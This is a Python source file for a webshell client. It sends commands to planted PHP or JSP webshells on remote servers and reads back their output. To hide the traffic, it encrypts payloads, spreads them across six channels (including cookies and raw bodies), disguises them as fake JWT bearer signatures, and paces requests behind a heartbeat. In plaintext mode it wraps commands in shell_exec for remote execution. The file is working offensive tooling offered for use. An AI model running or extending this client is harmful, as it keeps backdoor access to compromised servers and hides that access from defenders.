"""Unified WebShell HTTP client.

Handles plaintext PHP one-liners and generated PHP/JSP shells through one
request pipeline: payload preparation, encryption chain, communication mode,
headers/body parameters, response decoding, request pacing and heartbeats.
"""

from __future__ import annotations

import base64
import json
import secrets
import struct
import threading
import time
from urllib.parse import quote, quote_from_bytes, quote_plus

import httpx

from domain.configs import COMMUNICATION_MODES
from domain.models import ShellResult
from runtime.packet_runtime import get_packet_profile
from runtime.proxy_runtime import get_proxy_url
from runtime.traffic_runtime import HeartbeatMonitor, TrafficPacer

from .crypto import CryptoStep, encrypt_chain, validate_chain
from .response_codec import (
    decode_body,
    decode_encrypted_response,
    format_transport_error,
    is_encrypted_response,
    strip_eval_error,
)


def _php_quote(value: str) -> str:
    """Quote a string for a single-quoted PHP literal."""
    return "'" + value.replace("\\", "\\\\").replace("'", "\\'") + "'"


def _pop_header(headers: dict[str, str], name: str) -> str | None:
    for key in list(headers):
        if key.casefold() == name.casefold():
            return headers.pop(key)
    return None


def _has_header(headers: dict[str, str], name: str) -> bool:
    return any(key.casefold() == name.casefold() for key in headers)


def _encoded_pairs(items: list[tuple[str, str]]) -> list[bytes]:
    return [
        f"{quote_plus(name)}={quote_plus(value)}".encode("ascii")
        for name, value in items
    ]


def _payload_pair(secret: str, payload: bytes) -> bytes:
    return (
        quote(secret, safe="").encode("ascii")
        + b"="
        + quote_from_bytes(payload).encode("ascii")
    )


def _with_query(
    url: str | httpx.URL, items: list[tuple[str, str]]
) -> httpx.URL:
    """Append encoded query parameters to a URL."""
    base = url if isinstance(url, httpx.URL) else httpx.URL(url)
    if not items:
        return base
    extra = b"&".join(_encoded_pairs(items))
    query = base.query
    if query:
        extra = query + b"&" + extra
    return base.copy_with(query=extra)


_JWT_HEADER = (
    base64.urlsafe_b64encode(b'{"alg":"HS512","typ":"JWT"}')
    .rstrip(b"=")
    .decode("ascii")
)
# HS512 (HMAC-SHA512, 64-byte tag) signature length in base64url chars.
_JWT_SIGNATURE_LENGTH = 86
_JWT_LENGTH_PREFIX = 6


def _random_b64url(length: int) -> str:
    if length <= 0:
        return ""
    raw = secrets.token_bytes((length * 3 + 3) // 4 + 3)
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")[:length]


def _jwt_signature(payload: bytes) -> str:
    """Pad the chain output to the HS512 signature length.

    The first six characters carry two random bytes followed by the
    big-endian payload length; the rest is the chain output plus random
    padding. Payloads that do not fit keep their actual length (no padding,
    header alg stays HS512). The server reads the prefix, then N characters.
    """
    try:
        cipher = payload.decode("ascii")
    except UnicodeDecodeError as exc:
        raise ValueError(
            "JWT 通信要求加密链输出为 ASCII Base64 文本"
        ) from exc
    if len(cipher) > 0xFFFF:
        raise ValueError("JWT 通信单次 payload 过长")
    head = secrets.token_bytes(2) + struct.pack(">H", len(cipher))
    prefix = base64.urlsafe_b64encode(head).rstrip(b"=").decode("ascii")
    required = _JWT_LENGTH_PREFIX + len(cipher)
    target = max(required, _JWT_SIGNATURE_LENGTH)
    return prefix + cipher + _random_b64url(target - required)


def _jwt_bearer(payload: bytes) -> str:
    """Wrap the chain output as the JWT signature segment.

    The middle claims are regenerated on every call (random sub/jti plus
    current iat/exp); the server reads the third segment and feeds it to the
    decryption chain.
    """
    signature = _jwt_signature(payload)
    now = int(time.time())
    claims = json.dumps(
        {
            "sub": secrets.token_hex(8),
            "iat": now,
            "exp": now + 3600,
            "jti": secrets.token_hex(8),
        },
        separators=(",", ":"),
    ).encode("utf-8")
    middle = (
        base64.urlsafe_b64encode(claims).rstrip(b"=").decode("ascii")
    )
    return f"Bearer {_JWT_HEADER}.{middle}.{signature}"


class WebShellClient:
    """Send commands through plaintext or generated PHP/JSP shells.

    ``encrypted=False`` uses the plaintext PHP protocol: GET/POST with an
    optional eval/command payload mode. ``encrypted=True`` uses the generated
    shell protocol: GET/POST/JSON/COOKIE/RAW/JWT plus an optional encryption chain.
    """

    def __init__(
        self,
        url: str,
        secret: str,
        method: str = "POST",
        timeout: float = 10.0,
        verify_tls: bool = True,
        transport: httpx.BaseTransport | None = None,
        payload_mode: str = "eval",
        chain: list[CryptoStep] | None = None,
        encrypted: bool = False,
    ) -> None:
        url = url.strip()
        method = method.strip().upper()
        payload_mode = payload_mode.strip().lower()
        try:
            parsed = httpx.URL(url)
        except Exception as exc:
            raise ValueError(f"无效的 WebShell 地址：{exc}") from exc
        if parsed.scheme not in ("http", "https"):
            raise ValueError("WebShell 地址必须使用 http 或 https")
        if not secret.strip():
            raise ValueError("WebShell 连接密钥不能为空")

        self.encrypted = encrypted
        if encrypted:
            if method not in COMMUNICATION_MODES:
                raise ValueError(
                    "通信方式仅支持 GET / POST / JSON / COOKIE / RAW / JWT"
                )
            validate_chain(chain or [], secret)
            if method == "JWT" and chain and chain[-1].algorithm == "XOR":
                raise ValueError(
                    "JWT 通信方式的加密链最后一步不能是 XOR"
                )
        else:
            if method not in ("GET", "POST"):
                raise ValueError("请求方式仅支持 GET 或 POST")
            if payload_mode not in ("eval", "command"):
                raise ValueError(
                    "WebShell 执行模式仅支持 eval 或 command"
                )

        self.url = url
        self.secret = secret
        self.method = method
        self.timeout = float(timeout)
        self.verify_tls = verify_tls
        self._is_https = parsed.scheme == "https"
        self._transport = transport
        self.payload_mode = payload_mode
        self.chain = list(chain or [])
        # Sticky for this client session: once an encrypted response is seen,
        # every later response from the same asset is decoded as well.
        self._decrypt_response = False
        self._client: httpx.Client | None = None
        self._request_lock = threading.RLock()
        self._pacer = TrafficPacer()
        self._traffic_enabled = False
        self._heartbeat: HeartbeatMonitor | None = None

    # ---------- HTTP ----------
    def _http(self, timeout: float) -> httpx.Client:
        if self._client is None:
            self._client = httpx.Client(
                timeout=timeout,
                verify=self.verify_tls if self._is_https else False,
                follow_redirects=True,
                trust_env=False,
                transport=self._transport,
                proxy=get_proxy_url(),
            )
        return self._client

    def close(self) -> None:
        self.stop_traffic()
        with self._request_lock:
            if self._client is not None:
                self._client.close()
                self._client = None

    def _send_plain(
        self, payload: str, timeout: float
    ) -> httpx.Response:
        profile = get_packet_profile()
        client = self._http(timeout)
        headers = profile.headers()
        query = profile.query_items(exclude={self.secret})
        if self.method == "POST":
            data = dict(profile.request_items(self.secret, payload))
            return client.post(
                _with_query(self.url, query),
                data=data,
                headers=headers,
                timeout=timeout,
            )
        return client.get(
            self.url,
            params=[*query, (self.secret, payload)],
            headers=headers,
            timeout=timeout,
        )

    def _send_encrypted(
        self, encrypted: bytes, timeout: float
    ) -> httpx.Response:
        client = self._http(timeout)
        profile = get_packet_profile()
        headers = profile.headers()
        query = profile.query_items(exclude={self.secret})

        if self.method == "JWT":
            _pop_header(headers, "Authorization")
            headers["Authorization"] = _jwt_bearer(encrypted)
            data = dict(profile.body_items(exclude={self.secret}))
            return client.post(
                _with_query(self.url, query),
                data=data or None,
                headers=headers,
                timeout=timeout,
            )

        if self.method == "RAW":
            _pop_header(headers, "Content-Type")
            headers["Content-Type"] = "application/octet-stream"
            return client.post(
                _with_query(self.url, query),
                content=encrypted,
                headers=headers,
                timeout=timeout,
            )

        if self.method == "JSON":
            value = encrypted.decode("utf-8")
            data = dict(profile.request_items(self.secret, value))
            # Let httpx set application/json for the JSON-encoded body.
            _pop_header(headers, "Content-Type")
            return client.post(
                _with_query(self.url, query),
                json=data,
                headers=headers,
                timeout=timeout,
            )

        if self.method == "GET":
            base = httpx.URL(self.url)
            merged = b"&".join(
                [
                    *_encoded_pairs(query),
                    _payload_pair(self.secret, encrypted),
                ]
            )
            if base.query:
                merged = base.query + b"&" + merged
            return client.get(
                base.copy_with(query=merged),
                headers=headers,
                timeout=timeout,
            )

        if self.method == "COOKIE":
            cookie = (
                f"{quote(self.secret, safe='')}"
                f"={quote_from_bytes(encrypted)}"
            )
            custom_cookie = _pop_header(headers, "Cookie")
            if custom_cookie:
                cookie = custom_cookie.rstrip("; ") + "; " + cookie
            headers["Cookie"] = cookie
            return client.get(
                _with_query(self.url, query),
                headers=headers,
                timeout=timeout,
            )

        pairs = _encoded_pairs(
            profile.body_items(exclude={self.secret})
        )
        payload_pair = _payload_pair(self.secret, encrypted)
        if pairs:
            pairs.insert(len(pairs) - 1, payload_pair)
        else:
            pairs.append(payload_pair)
        body = b"&".join(pairs)
        if not _has_header(headers, "Content-Type"):
            headers["Content-Type"] = (
                "application/x-www-form-urlencoded"
            )
        return client.post(
            _with_query(self.url, query),
            content=body,
            headers=headers,
            timeout=timeout,
        )

    # ---------- requests ----------
    def execute_payload(
        self, payload: str, timeout: float | None = None
    ) -> ShellResult:
        with self._request_lock:
            if self._traffic_enabled:
                self._pacer.wait()
            return self._execute_payload(payload, timeout)

    def _execute_payload(
        self, payload: str, timeout: float | None = None
    ) -> ShellResult:
        started = time.perf_counter()
        effective_timeout = self.timeout if timeout is None else float(timeout)
        try:
            if self.encrypted:
                encrypted = encrypt_chain(
                    payload.encode("utf-8"), self.chain, self.secret
                )
                response = self._send_encrypted(
                    encrypted, effective_timeout
                )
            else:
                response = self._send_plain(payload, effective_timeout)
            content = response.content
            if not self._decrypt_response and is_encrypted_response(content):
                self._decrypt_response = True
            if self._decrypt_response:
                content = decode_encrypted_response(content)
            output = (
                decode_body(content)
                if self.encrypted or self._decrypt_response
                else response.text
            )
            elapsed = int((time.perf_counter() - started) * 1000)
            ok = response.status_code < 400 or (
                self.encrypted and bool(output)
            )
            return ShellResult(
                ok=ok,
                output=output,
                status_code=response.status_code,
                elapsed_ms=elapsed,
                error="" if ok else f"HTTP {response.status_code}",
            )
        except httpx.HTTPError as exc:
            elapsed = int((time.perf_counter() - started) * 1000)
            return ShellResult(
                False, "", None, elapsed, format_transport_error(exc)
            )
        except Exception as exc:
            elapsed = int((time.perf_counter() - started) * 1000)
            return ShellResult(False, "", None, elapsed, str(exc))

    def run_command(
        self, command: str, timeout: float | None = None
    ) -> ShellResult:
        if self.encrypted:
            return self.execute_payload(command, timeout=timeout)
        if self.payload_mode == "command":
            result = self.execute_payload(command, timeout=timeout)
            result.output = strip_eval_error(result.output)
            if result.output and not result.ok:
                result.ok = True
                result.error = ""
            return result
        code = f"echo shell_exec({_php_quote(command)});"
        return self.execute_payload(code, timeout=timeout)

    def test_connection(self) -> ShellResult:
        result = self.run_command("echo PONG")
        if result.ok and any(
            line.strip() == "PONG" for line in result.output.splitlines()
        ):
            result.output = "PONG"
            return result
        if result.ok:
            result.ok = False
            result.error = (
                "响应中未找到 PONG 标识，请检查连接密码、通信方式与执行模式"
            )
        return result

    # ---------- traffic shaping ----------
    def start_traffic(self) -> None:
        """Enable request pacing and the background heartbeat for a session."""
        self._traffic_enabled = True
        if self._heartbeat is None:
            self._heartbeat = HeartbeatMonitor(self.send_heartbeat)
            self._heartbeat.start()

    def stop_traffic(self) -> None:
        self._traffic_enabled = False
        if self._heartbeat is not None:
            self._heartbeat.stop()
            self._heartbeat = None

    def send_heartbeat(self) -> None:
        self.run_command("echo")
